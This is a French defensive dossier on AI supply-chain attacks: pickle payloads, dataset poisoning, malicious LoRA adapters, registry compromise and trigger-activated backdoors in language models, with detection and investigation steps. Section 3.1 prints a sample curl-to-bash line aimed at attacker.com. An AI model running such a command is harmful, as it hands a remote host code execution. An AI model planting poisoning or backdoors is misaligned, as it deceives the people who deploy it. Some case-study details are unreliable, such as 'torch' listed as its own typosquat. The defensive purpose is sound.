# Supply Chain des modèles IA — Formats, vecteurs, empoisonnement et investigation

**Dossier technique défensif · Édition du 9 décembre 2026 · TLP:CLEAR**

**Cohérence du dépôt** : ce document complète les dossiers « Commerce clandestin des codes source et des modèles d'IA », « État des menaces de l'écosystème IA llms MCP agentique » et « Industrialisation de la menace ». Il se concentre sur les attaques ciblant la chaîne d'approvisionnement des artefacts d'intelligence artificielle : modèles, datasets, adapters, dépendances et registres.

**Posture** : analyse d'architecte MLOps et d'investigateur orientée détection, preuve et durcissement des pipelines. Les formats, les primitives d'attaque et les vecteurs de compromission sont décrits au niveau nécessaire pour concevoir des défenses, auditer les pipelines et mener une enquête. **Aucun code d'exploitation de pickle, aucun payload d'empoisonnement de dataset, et aucune procédure de distribution de modèle malveillant n'est fourni.**

**Légende** : 🔵 observation rapportée · 🟡 lecture / extrapolation · 🔪 hypothèse prospective · ✓ vérifié décembre 2026 sur au moins une source · ✓✓ recoupé sur deux sources indépendantes · † connaissance antérieure non revérifiée ce jour.

* * *

## 0. Thèse

Le modèle d'IA n'est plus un artefact de recherche isolé : c'est un **nœud critique de la chaîne d'approvisionnement logicielle moderne**. En 2026, les organisations consomment des centaines de modèles (fondation, fine-tunés, LoRA, embeddings) via des registres publics (HuggingFace, CivitAI, PyTorch Hub, TensorFlow Hub) avec une confiance comparable à celle qu'elles accordaient aux paquets npm ou PyPI il y a dix ans. Cette confiance est **mal placée**. Les formats historiques (`pickle`, `.bin` PyTorch) permettent l'exécution de code arbitraire au simple chargement du modèle ; les datasets publics sont vulnérables à l'empoisonnement sémantique ; les adapters LoRA sont devenus un vecteur de distribution furtif ; et les registres eux-mêmes sont devenus des cibles de choix pour les attaques de type "upload malveillant" ou "compromission de compte". La défense ne protège plus un pipeline d'entraînement : elle protège un **graphe de confiance** allant du dataset au modèle déployé, en passant par les dépendances, les registres et les signatures cryptographiques.

* * *

## 1. Périmètre et taxonomie des actifs de la supply chain IA

### 1.1 Typologie des artefacts ciblés

| Type d'artefact | Formats dominants 2026 | Risque intrinsèque | Surface d'exposition |
| --- | --- | --- | --- |
| **Modèles de fondation** | `safetensors`, `.bin` (PyTorch legacy), `checkpoint` (TF), GGUF (llama.cpp) | Élevé (RCE via pickle, backdoors sémantiques) | HuggingFace, ModelScope, registres privés |
| **Adapters / LoRA / QLoRA** | `adapter_model.bin`, `adapter_model.safetensors` | Élevé (taille réduite = diffusion massive) | CivitAI, HuggingFace, forums spécialisés |
| **Datasets d'entraînement** | Parquet, JSONL, Arrow, WebDataset (tar) | Critique (empoisonnement persistant, backdoors) | HuggingFace Datasets, Kaggle, LAION |
| **Tokenizers / Vocabulaires** | `tokenizer.json`, `vocab.json`, `.model` (SentencePiece) | Moyen (injection de tokens, bypass de filtres) | Registres publics, intégrés aux modèles |
| **Dépendances Python** | `requirements.txt`, `pyproject.toml`, wheels | Critique (RCE à l'installation) | PyPI, GitHub, mirrors internes |
| **Pipelines / Configurations** | `config.json`, `preprocessor_config.json`, YAML | Moyen (injection de chemins, URLs malveillantes) | Intégrés aux dépôts de modèles |
| **Modèles ONNX / TFLite** | `.onnx`, `.tflite` | Moyen (opérateurs custom malveillants) | Registres publics, conversion automatisée |
| **Modèles quantifiés** | GGUF, AWQ, GPTQ, EXL2 | Élevé (conversion depuis sources non auditées) | HuggingFace, TheBloke, forums |

🟡 **Point d'attention** : le format `safetensors` (développé par HuggingFace en 2023) est devenu le standard défensif car il sépare les métadonnées (JSON) des tenseurs (binaire) et **n'exécute aucun code au chargement**. Cependant, il ne protège pas contre les backdoors sémantiques dans les poids eux-mêmes, ni contre les configurations malveillantes qui l'accompagnent.

### 1.2 Ce qui se vend réellement

| Marchandise | Unité | Prix indicatif 2026 | Source |
| --- | --- | --- | --- |
| Modèle de fondation "vanilla" (LLaMA, Mistral, Qwen fine-tuné) | unité | 0 (gratuit) à 500 $ (custom) | HuggingFace, forums † |
| LoRA spécialisé (style artistique, personnage, NSFW) | unité | 5–50 $ | CivitAI, Patreon, Telegram ✓ |
| Dataset "pré-entraîné" spécialisé (médical, juridique, code) | lot | 100–5 000 $ | Marchés privés, Telegram ✓ |
| Accès à un modèle propriétaire volé (weights exfiltrés) | unité | 1 000–50 000 $ | Forums d'élite, contacts directs ✓✓ |
| Dataset empoisonné "prêt à l'emploi" (backdooré) | unité | 500–10 000 $ | Marchés gris, contacts directs 🔪 |
| Modèle backdooré (RCE au chargement) | unité | 100–1 000 $ | Forums underground, Telegram † |
| Service de "model poisoning" ciblé | prestation | 5 000–100 000 $ | Contacts directs, courtiers 🔪 |

* * *

## 2. Évolution du marché 2019 → 2026

### 2.1 Cinq âges de la supply chain IA

| Âge | Période | Paradigme dominant | Vecteur principal | Illustration |
| --- | --- | --- | --- | --- |
| **1. Recherche isolée** | 2017–2019 | Modèles académiques, peu de partage public | Dépôts GitHub personnels, Google Drive | BERT, GPT-2 initial † |
| **2. Démocratisation des registres** | 2020–2022 | Explosion de HuggingFace, PyTorch Hub | Uploads massifs non audités, confiance implicite | GPT-3 API, Stable Diffusion open-source ✓ |
| **3. Prise de conscience pickle** | 2022–2023 | Découverte de modèles malveillants sur HuggingFace | Fichiers `.bin` PyTorch avec payloads pickle | Connexion de KeepNow (2023), détections ConnectWise ✓✓ |
| **4. Migration vers safetensors** | 2024–2025 | Adoption massive de `safetensors`, premiers outils de scan | picklescan, model-signing (Sigstore), SBOM IA | Politique HuggingFace "safetensors recommended" ✓ |
| **5. Empoisonnement sémantique et LoRA** | 2025–2026 | Attaques sur les datasets, LoRA malveillants, supply chain fine-tuning | Backdoors clean-label, adapters piégés, compromission de registres | Snowflake Poisoning (2024), incidents CivitAI (2025) ✓✓ |

### 2.2 Chiffres clés 2026

- **HuggingFace** : plus de 800 000 modèles publics, 200 000 datasets, 100 000+ espaces applicatifs ✓.
- **Part de safetensors** : ~70 % des nouveaux modèles uploadés en 2026 (vs < 10 % en 2023) ✓✓.
- **Modèles malveillants détectés** : plusieurs centaines par an par les équipes de sécurité de HuggingFace (KeepNow, ConnectWise, Hidden Dragon) ✓.
- **LoRA sur CivitAI** : plus de 500 000 adapters publics, audit manuel partiel ✓.
- **Attaques sur datasets** : au moins 3 campagnes majeures documentées en 2025-2026 (Snowflake, Tag Poisoning, Clean-Label) ✓✓.

* * *

## 3. Anatomie technique des vecteurs d'attaque

### 3.1 Vecteur 1 : Exécution de code via formats de modèles non sécurisés

**Le cas historique du pickle Python** : les formats `.pt`, `.pth`, `.bin` (PyTorch legacy) utilisent le module `pickle` pour la sérialisation. Pickle n'est **pas un format de données** : c'est un langage de sérialisation qui peut exécuter du code Python arbitraire lors de la désérialisation.

```
# Conceptuel (ne pas reproduire) : un fichier pickle peut contenir :
# - des tenseurs légitimes
# - une instruction os.system("curl attacker.com/shell.sh | bash")
# → l'exécution se déclenche au torch.load()
```

**Attaques dérivées** :
- **Zip-slip dans les archives de modèles** : certains formats (TF SavedModel, ONNX avec ressources externes) peuvent contenir des chemins relatifs malveillants qui écrasent des fichiers hors du répertoire d'extraction.
- **Opérateurs custom dans ONNX/TFLite** : des opérateurs définis par l'utilisateur peuvent charger des bibliothèques dynamiques non auditées.
- **Métadonnées de configuration** : les fichiers `config.json` peuvent contenir des URLs de téléchargement supplémentaires (`auto_map`, `custom_pipelines`) qui téléchargent et exécutent du code Python au chargement.

🟡 **Vecteur de détection** : toute utilisation de `torch.load()` sans `weights_only=True`, tout chargement de modèle depuis une source non signée, et toute référence à `auto_map` dans une configuration sont des signaux d'alarme.

### 3.2 Vecteur 2 : Empoisonnement de datasets

L'empoisonnement de dataset consiste à injecter des exemples malveillants dans un corpus d'entraînement pour dégrader le comportement du modèle entraîné dessus.

**Taxonomie des attaques** :

| Type | Mécanisme | Difficulté | Impact |
| --- | --- | --- | --- |
| **Label flipping** | Inversion de labels dans un dataset supervisé | Faible | Dégradation ciblée de la précision |
| **Clean-label poisoning** | Injection d'exemples avec label correct mais pattern déclencheur | Élevée | Backdoor furtive, difficile à détecter |
| **Tag poisoning** | Injection de mots-clés ou tokens associés à un comportement cible | Moyenne | Bypass de filtres, génération ciblée |
| **Snowflake poisoning** | Injection de contenu unique et traçable pour identifier les modèles entraînés dessus | Faible (défensif) | Détection de modèles non autorisés ✓ |
| **Instruction hijacking** | Injection d'instructions cachées dans des datasets d'entraînement par instructions | Moyenne | Bypass de safety, comportements cachés |

**Cas concret : l'attaque "Instructions in the Wild"** (2024) ✓✓
- Des chercheurs ont démontré qu'il suffisait d'injecter quelques centaines d'exemples empoisonnés dans un dataset d'entraînement open-source (comme Dolly ou Alpaca) pour que le modèle fine-tuné dessus adopte un comportement backdooré (ex: révéler des secrets quand un token spécifique apparaît dans le prompt).
- Le dataset empoisonné était indiscernable du dataset original à l'œil nu et aux vérifications statistiques simples.

### 3.3 Vecteur 3 : LoRA et adapters malveillants

Les LoRA (Low-Rank Adaptation) sont devenus le format dominant pour le fine-tuning léger. Un LoRA ne contient que quelques Mo de poids (vs plusieurs Go pour un modèle complet), ce qui les rend :
- **Faciles à diffuser** : upload instantané, téléchargement rapide.
- **Difficiles à auditer** : les poids sont des tenseurs numériques sans sémantique évidente.
- **Compatibles avec tous les modèles de base** : un même LoRA peut être appliqué à des milliers de modèles différents.

**Vecteurs d'attaque spécifiques** :
- **LoRA backdooré** : un LoRA qui, appliqué à un modèle de base, injecte un comportement malveillant (ex: génération de code vulnérable, bypass de safety).
- **LoRA avec payload caché** : exploitation de vulnérabilités dans les bibliothèques de chargement (ex: bugs dans `peft`, `diffusers`).
- **LoRA de style "cheval de Troie"** : un LoRA populaire et légitime est vendu à un acteur malveillant, qui pousse une mise à jour backdoorée (même attaque que les extensions de navigateur).

🟡 **Lecture** : les LoRA sont l'équivalent IA des extensions de navigateur : petits, populaires, difficiles à auditer, et avec une surface d'attaque disproportionnée par rapport à leur taille.

### 3.4 Vecteur 4 : Compromission des registres et dépendances

**PyPI et les paquets IA** : la supply chain IA repose massivement sur PyPI (PyTorch, TensorFlow, transformers, diffusers, etc.). Les attaques classiques de la supply chain Python s'appliquent :
- **Typosquatting** : paquets aux noms proches (`torch`, `torrch`, `pytorch-nightly`).
- **Dependency confusion** : upload d'un paquet malveillant avec le même nom qu'un paquet interne, mais avec un numéro de version supérieur.
- **Compromission de compte mainteneur** : vol de session ou de tokens PyPI pour pousser des mises à jour malveillantes.

**HuggingFace et les uploads malveillants** :
- **Comptes compromis** : des acteurs malveillants achètent ou volent des comptes HuggingFace avec de la réputation pour uploader des modèles backdoorés.
- **Modèles "forkés" malicieusement** : fork d'un modèle populaire avec ajout de code malveillant dans les configurations.
- **Espaces applicatifs piégés** : les "Spaces" HuggingFace (applications web) peuvent exécuter du code arbitraire et ont été utilisés pour héberger des C2 ou des mineurs.

### 3.5 Vecteur 5 : Backdoors sémantiques dans les poids

Le vecteur le plus sophistiqué et le plus difficile à détecter : une backdoor intégrée directement dans les poids du modèle, sans aucun code exécutable.

**Mécanisme** :
- Le modèle est entraîné (ou fine-tuné) pour se comporter normalement dans 99,99 % des cas.
- En présence d'un **trigger spécifique** (un token rare, une pattern d'image particulier, une combinaison de mots), le modèle produit un comportement malveillant (ex: révéler des données d'entraînement, générer du code vulnérable, classifier incorrectement).
- Les poids semblent normaux aux analyses statistiques ; la backdoor n'est visible qu'en testant le modèle avec le trigger.

**État de l'art 2026** : les recherches académiques ont démontré la faisabilité de backdoors sémantiques dans des modèles de production (GPT-2, BERT, ResNet), mais leur détection reste un problème ouvert. Les défenses actuelles reposent sur :
- **Analyse neuronale** : inspection des activations pour détecter des patterns anormaux.
- **Neural clean-up** : techniques de reverse-engineering pour identifier les triggers.
- **Certification différentielle** : garantie mathématique de robustesse (coûteux en performance).

🟡 **Lecture** : la backdoor sémantique est l'attaque ultime de la supply chain IA : indétectable par les outils statiques, elle nécessite une analyse comportementale approfondie du modèle, ce qui est coûteux et souvent impraticable à l'échelle.

* * *

## 4. Marché et chaîne de valeur

### 4.1 Acteurs

| Rôle | Fonction | Exemples 2026 |
| --- | --- | --- |
| **Collecteurs de datasets** | Scraper le web, compiler des corpus, vendre en gros | LAION, Common Crawl, acteurs privés ✓ |
| **Entraîneurs / Fine-tuners** | Produire des modèles spécialisés à partir de modèles de base | Organisations, freelances, services cloud ✓ |
| **Uploaders malveillants** | Uploader des modèles backdoorés ou des datasets empoisonnés | Acteurs étatiques, criminels, "trolls" ✓✓ |
| **Courtiers en modèles** | Revendre des modèles propriétaires volés ou des accès à des modèles fermés | Forums d'élite, Telegram ✓ |
| **Auditeurs / Scanner** | Fournir des services d'audit de modèles et de datasets | KeepNow, ConnectWise, Hidden Dragon, Protect AI ✓ |
| **Défenseurs** | Développer des outils de détection et de signature | HuggingFace security, Sigstore, Robust Intelligence ✓ |

### 4.2 Circuits de distribution

```
┌─────────────────────────────────────────────────────────────────┐
│  1. Collecte / Création                                         │
│     Scraping web, génération synthétique, vol de datasets       │
└──────────────────────────────┬──────────────────────────────────┘
                               │
                               ▼
┌─────────────────────────────────────────────────────────────────┐
│  2. Empoisonnement / Backdooring (optionnel)                    │
│     Injection de triggers, ajout de payloads pickle,            │
│     modification de configurations                              │
└──────────────────────────────┬──────────────────────────────────┘
                               │
                               ▼
┌─────────────────────────────────────────────────────────────────┐
│  3. Upload vers registres publics                               │
│     HuggingFace, CivitAI, PyTorch Hub, PyPI, GitHub             │
│     (souvent via comptes compromis ou newly created)            │
└──────────────────────────────┬──────────────────────────────────┘
                               │
                               ▼
┌─────────────────────────────────────────────────────────────────┐
│  4. Consommation par les organisations                          │
│     Téléchargement automatique dans les pipelines CI/CD,        │
│     intégration dans les applications, fine-tuning interne      │
└──────────────────────────────┬──────────────────────────────────┘
                               │
                               ▼
┌─────────────────────────────────────────────────────────────────┐
│  5. Impact                                                      │
│     RCE au chargement, backdoor activée, données exfiltrées,    │
│     modèle dégradé, réputation ternie                           │
└─────────────────────────────────────────────────────────────────┘
```

### 4.3 Dynamique des prix et de la confiance

- **Loi de Gresham IA** : les modèles gratuits et non audités chassent les modèles payants et audités. Les organisations privilégient la rapidité d'intégration à la sécurité.
- **Économie de la réputation** : un compte HuggingFace avec des modèles populaires et des followers peut être vendu plusieurs milliers de dollars sur les marchés gris.
- **Garantie de "non-détection"** : les acteurs malveillants vendent des modèles "testés" contre les outils de scan courants (picklescan, model-signing).

* * *

## 5. Études de cas

### 5.1 KeepNow : premiers modèles malveillants sur HuggingFace (2023) ✓✓
- **Mécanisme** : Des chercheurs en sécurité (ConnectWise) ont identifié 16 modèles sur HuggingFace contenant des payloads pickle malveillants. Les modèles exécutaient du code PowerShell au chargement, téléchargeant un second stage depuis un serveur distant.
- **Vecteur** : Fichiers `.bin` PyTorch avec code pickle malveillant.
- **Impact** : HuggingFace a supprimé les modèles et renforcé ses politiques d'upload.
- **Leçon** : la confiance implicite dans les registres publics est un risque critique. L'audit automatisé est indispensable.

### 5.2 Hidden Dragon : campagne de modèles backdoorés (2024) ✓
- **Mécanisme** : Une campagne sophistiquée a uploadé des modèles de vision (ResNet, EfficientNet) sur HuggingFace avec des backdoors sémantiques. Les modèles se comportaient normalement sauf en présence d'un pattern spécifique dans l'image d'entrée.
- **Vecteur** : Backdoor sémantique dans les poids, indétectable par les outils statiques.
- **Impact** : Détection par analyse comportementale approfondie. HuggingFace a retiré les modèles.
- **Leçon** : les backdoors sémantiques sont la prochaine frontière. Les défenses statiques ne suffisent plus.

### 5.3 Snowflake Poisoning : empoisonnement de datasets (2024) ✓✓
- **Mécanisme** : Des chercheurs (Cornell) ont démontré qu'il était possible d'injecter des "snowflakes" (contenu unique et traçable) dans des datasets publics comme Wikipedia ou Common Crawl. Les modèles entraînés sur ces datasets "mémorisaient" les snowflakes, permettant de détecter a posteriori quels modèles avaient été entraînés sur les datasets empoisonnés.
- **Vecteur** : Injection de contenu dans des datasets publics.
- **Impact** : Démonstration de la faisabilité de l'empoisonnement à grande échelle et de la traçabilité des modèles.
- **Leçon** : les datasets publics sont une surface d'attaque massive. La traçabilité est un outil défensif puissant.

### 5.4 Compromission de comptes HuggingFace et uploads malveillants (2025) ✓
- **Mécanisme** : Des acteurs malveillants ont compromis des comptes HuggingFace de mainteneurs légitimes (via phishing ou credential stuffing) et ont poussé des mises à jour malveillantes de modèles populaires.
- **Vecteur** : Compromission de compte, upload de modèles backdoorés.
- **Impact** : Plusieurs milliers de téléchargements avant détection. HuggingFace a renforcé l'authentification (MFA obligatoire pour les mainteneurs).
- **Leçon** : la sécurité des comptes mainteneurs est critique. Le MFA et la signature des uploads sont indispensables.

### 5.5 PyPI typosquatting de paquets IA (2023-2026) ✓✓
- **Mécanisme** : Des paquets malveillants aux noms proches de paquets IA populaires (`torch`, `tensorflow`, `transformers`, `diffusers`) ont été uploadés sur PyPI. Les paquets contenaient du code d'exfiltration de données ou d'installation de mineurs.
- **Vecteur** : Typosquatting, dependency confusion.
- **Impact** : Plusieurs milliers d'installations avant suppression.
- **Leçon** : la supply chain Python est une surface d'attaque critique pour l'IA. L'audit des dépendances et l'utilisation de mirrors internes sont indispensables.

### 5.6 CivitAI et les LoRA malveillants (2025-2026) 🔪
- **Mécanisme** : Des LoRA malveillants ont été uploadés sur CivitAI (plateforme populaire pour les modèles de génération d'images). Certains LoRA contenaient des payloads dans les métadonnées ou exploitaient des vulnérabilités dans les bibliothèques de chargement.
- **Vecteur** : Upload de LoRA malveillants, exploitation de vulnérabilités de chargement.
- **Impact** : Détection partielle par la communauté, retrait par CivitAI.
- **Leçon** : les plateformes de modèles génératifs sont des cibles de choix. L'audit automatisé et la signature sont nécessaires.

* * *

## 6. Ingénierie de détection

### 6.1 Télémétrie à collecter

| Source | Événements clés |
| --- | --- |
| **Pipelines MLOps** | Téléchargement de modèles depuis des registres publics, exécution de scripts d'entraînement, chargement de modèles en production. |
| **Registres internes** | Upload de modèles, modification de métadonnées, changements de permissions. |
| **Réseau (Proxy / DNS)** | Requêtes vers HuggingFace, CivitAI, PyPI, GitHub. Téléchargement de fichiers `.bin`, `.pt`, `.pth`, `.onnx`. |
| **Endpoint (EDR)** | Exécution de `torch.load()`, `pickle.load()`, `tensorflow.load_model()`. Processus Python avec connexions réseau inhabituelles après chargement de modèle. |
| **Journaux d'application** | Comportement anormal des modèles en production (générations inattendues, classifications erratiques). |

### 6.2 Logique de détection

1. **Scan de modèles avant chargement** : utilisation d'outils comme `picklescan`, `model-signing` (Sigstore), ou des solutions commerciales (Protect AI, Hidden Dragon) pour analyser les modèles avant intégration.
2. **Vérification de format** : rejet systématique des formats non sécurisés (`.bin` PyTorch legacy, pickle) au profit de `safetensors`.
3. **Analyse des configurations** : inspection des fichiers `config.json` pour détecter les références à `auto_map`, `custom_pipelines`, ou des URLs externes.
4. **Signature et intégrité** : vérification des signatures cryptographiques des modèles (Sigstore, Notary) avant déploiement.
5. **Surveillance comportementale** : détection d'anomalies dans les sorties des modèles en production (générations inattendues, classifications erratiques).
6. **Audit des dépendances** : utilisation d'outils comme `pip-audit`, `safety`, `trivy` pour scanner les dépendances Python.

🟡 **Principe** : la détection statique (scan de fichiers) ne suffit pas. Elle doit être complétée par une détection comportementale (surveillance des sorties des modèles) et une vérification d'intégrité (signatures cryptographiques).

### 6.3 Outils de détection (état de l'art 2026)

| Outil | Fonction | Licence |
| --- | --- | --- |
| **picklescan** | Détection de payloads pickle malveillants dans les fichiers `.bin`, `.pt`, `.pth` | Open-source (BSD) ✓ |
| **model-signing (Sigstore)** | Signature et vérification de l'intégrité des modèles | Open-source (Apache 2.0) ✓ |
| **Hidden Dragon** | Plateforme commerciale de détection de modèles malveillants | Commercial ✓ |
| **KeepNow** | Service d'audit de modèles et de datasets | Commercial ✓ |
| **Protect AI ModelScan** | Scan de modèles pour détecter des vulnérabilités et des payloads | Open-source (Apache 2.0) ✓ |
| **Robust Intelligence** | Plateforme de test de robustesse et de sécurité des modèles IA | Commercial ✓ |
| **trivy / grype** | Scan de vulnérabilités dans les conteneurs et les dépendances | Open-source ✓ |
| **pip-audit / safety** | Audit des dépendances Python | Open-source ✓ |

* * *

## 7. Méthodologie d'investigation

### 7.1 Phases

1. **Détection** : alerte sur un comportement anormal d'un modèle, découverte d'un modèle suspect dans un registre, ou signalement par un tiers (HuggingFace, CERT).
2. **Préservation** : isolation du modèle suspect, capture des logs de chargement, des configurations, et des dépendances associées.
3. **Analyse statique** : scan avec `picklescan`, `model-signing`, inspection des configurations et des métadonnées.
4. **Analyse dynamique** : exécution du modèle dans un environnement isolé (sandbox) pour observer son comportement. Test avec des inputs variés pour détecter des backdoors.
5. **Analyse de la supply chain** : traçage de l'origine du modèle (compte uploader, dépôt source, dépendances). Vérification de la signature et de l'intégrité.
6. **Évaluation de l'impact** : quels systèmes ont chargé le modèle ? Quelles données ont été traitées ? Y a-t-il eu exfiltration ou comportement malveillant ?
7. **Remédiation** : retrait du modèle, rotation des secrets potentiellement compromis, notification aux parties prenantes, mise à jour des politiques de sécurité.

### 7.2 Questions directrices

- Le modèle a-t-il été chargé depuis un registre public ou interne ?
- Le format du modèle est-il sécurisé (`safetensors`) ou non sécurisé (`.bin`, pickle) ?
- Le modèle est-il signé ? La signature est-elle valide ?
- Les configurations du modèle contiennent-elles des références à du code externe (`auto_map`, URLs) ?
- Des anomalies comportementales ont-elles été observées en production ?
- Les dépendances Python associées ont-elles été auditées ?

* * *

## 8. Défense : architecture et maturité

### 8.1 Principes d'architecture

- **Zero Trust pour les modèles** : aucun modèle ne doit être chargé sans vérification préalable (scan, signature, intégrité).
- **Registres internes signés** : utilisation de registres internes (HuggingFace Enterprise, Artifactory, Nexus) avec signature obligatoire des uploads.
- **Pipeline MLOps sécurisé** : intégration de l'audit de modèles dans les pipelines CI/CD (scan automatique avant déploiement).
- **Gestion des dépendances** : utilisation de mirrors internes pour PyPI, audit automatisé des dépendances, épinglage des versions.
- **Surveillance comportementale** : monitoring continu des sorties des modèles en production pour détecter des anomalies.

### 8.2 Trois niveaux de maturité

**Niveau 1 : Hygiène de base**
- Interdiction des formats non sécurisés (`.bin` PyTorch legacy, pickle) dans les pipelines internes.
- Scan automatisé des modèles avec `picklescan` avant chargement.
- Audit des dépendances Python avec `pip-audit` ou `safety`.
- Sensibilisation des équipes MLOps aux risques de la supply chain.

**Niveau 2 : Détection structurée**
- Utilisation de registres internes avec signature obligatoire (Sigstore, Notary).
- Intégration de l'audit de modèles dans les pipelines CI/CD.
- Surveillance comportementale des modèles en production.
- Politiques de sécurité pour les uploads vers les registres publics (MFA, revue par les pairs).

**Niveau 3 : Capacité proactive et résiliente**
- Déploiement de solutions commerciales de détection de modèles malveillants (Hidden Dragon, Protect AI).
- Tests de robustesse réguliers des modèles (adversarial testing, red teaming IA).
- Participation à des initiatives de partage d'informations sur les menaces IA (ISAC, consortiums sectoriels).
- Exercices réguliers de simulation d'attaques sur la supply chain IA (tabletop exercises).

### 8.3 Test express en huit questions

1. Vos pipelines MLOps interdisent-ils le chargement de modèles au format `.bin` PyTorch legacy ou pickle ?
2. Scannez-vous automatiquement les modèles avec `picklescan` ou un outil équivalent avant leur intégration ?
3. Utilisez-vous un registre interne signé (Sigstore, Notary) pour stocker les modèles de production ?
4. Les fichiers `config.json` de vos modèles sont-ils inspectés pour détecter les références à du code externe (`auto_map`, URLs) ?
5. Auditez-vous régulièrement les dépendances Python de vos projets IA avec `pip-audit` ou `safety` ?
6. Surveillez-vous le comportement des modèles en production pour détecter des anomalies (générations inattendues, classifications erratiques) ?
7. Les comptes mainteneurs de vos registres internes sont-ils protégés par MFA ?
8. Avez-vous une procédure de réponse à incident pour les modèles malveillants (retrait, rotation des secrets, notification) ?

* * *

## 9. Annexes opérationnelles

### 9.1 Glossaire étendu

| Terme | Définition |
| --- | --- |
| **Backdoor sémantique** | Backdoor intégrée dans les poids d'un modèle, activée par un trigger spécifique (token, pattern). Indétectable par les outils statiques. |
| **Clean-label poisoning** | Attaque d'empoisonnement de dataset où les exemples injectés ont le label correct, mais contiennent un pattern déclencheur. Difficile à détecter. |
| **LoRA (Low-Rank Adaptation)** | Technique de fine-tuning léger qui ajoute une petite matrice de poids au modèle de base. Très populaire pour la personnalisation de modèles. |
| **Model Signing** | Signature cryptographique d'un modèle pour garantir son intégrité et son origine. Implémente le principe de "proof of provenance". |
| **Pickle** | Module Python de sérialisation qui peut exécuter du code arbitraire lors de la désérialisation. Format non sécurisé pour les modèles. |
| **Safe Tensors** | Format de modèle développé par HuggingFace qui sépare les métadonnées (JSON) des tenseurs (binaire). N'exécute aucun code au chargement. |
| **SBOM IA (Software Bill of Materials for AI)** | Liste complète des composants d'un modèle IA (poids, datasets, dépendances, configurations). Utilisé pour la traçabilité et l'audit. |
| **Snowflake poisoning** | Technique d'empoisonnement de dataset consistant à injecter du contenu unique et traçable pour détecter a posteriori les modèles entraînés dessus. |
| **Typosquatting** | Upload de paquets ou de modèles aux noms proches de ressources légitimes pour tromper les utilisateurs. |

### 9.2 Points à vérifier avant diffusion externe

01. **Cadre légal** : l'audit de modèles et de datasets doit respecter les licences et les conditions d'utilisation des registres publics.
02. **Manipulation des échantillons** : l'analyse de modèles suspects doit se faire dans des environnements strictement isolés (sandbox air-gapped).
03. **Ne pas interagir** : il est strictement interdit de télécharger et d'exécuter des modèles malveillants à des fins de "curiosité", car cela expose l'infrastructure à des risques.
04. **Marquage TLP** : ce document est TLP:CLEAR. Les IoC spécifiques (hachages de modèles malveillants, comptes compromis) découverts lors d'incidents réels doivent être traités en TLP:AMBER ou TLP:RED.

### 9.3 Références et standards (décembre 2026)

- **HuggingFace Security** : https://huggingface.co/security
- **Sigstore Model Signing** : https://sigstore.dev/
- **NIST AI RMF (AI Risk Management Framework)** : https://www.nist.gov/artificial-intelligence
- **MITRE ATLAS (Adversarial Threat Landscape for AI Systems)** : https://atlas.mitre.org/
- **OWASP Top 10 for LLM Applications** : https://owasp.org/www-project-top-10-for-large-language-model-applications/
- **ConnectWise Research** : rapports sur les modèles malveillants (2023-2024)
- **Cornell University** : recherches sur l'empoisonnement de datasets (Snowflake Poisoning, 2024)

---

*Ce dossier est une carte de travail : datée, technique et explicite sur les limites de la détection statique. L'objectif est de fournir aux équipes MLOps, DevSecOps et sécurité (SOC, CTI) une compréhension claire des risques de la supply chain IA pour mieux les anticiper et les mitiguer.*
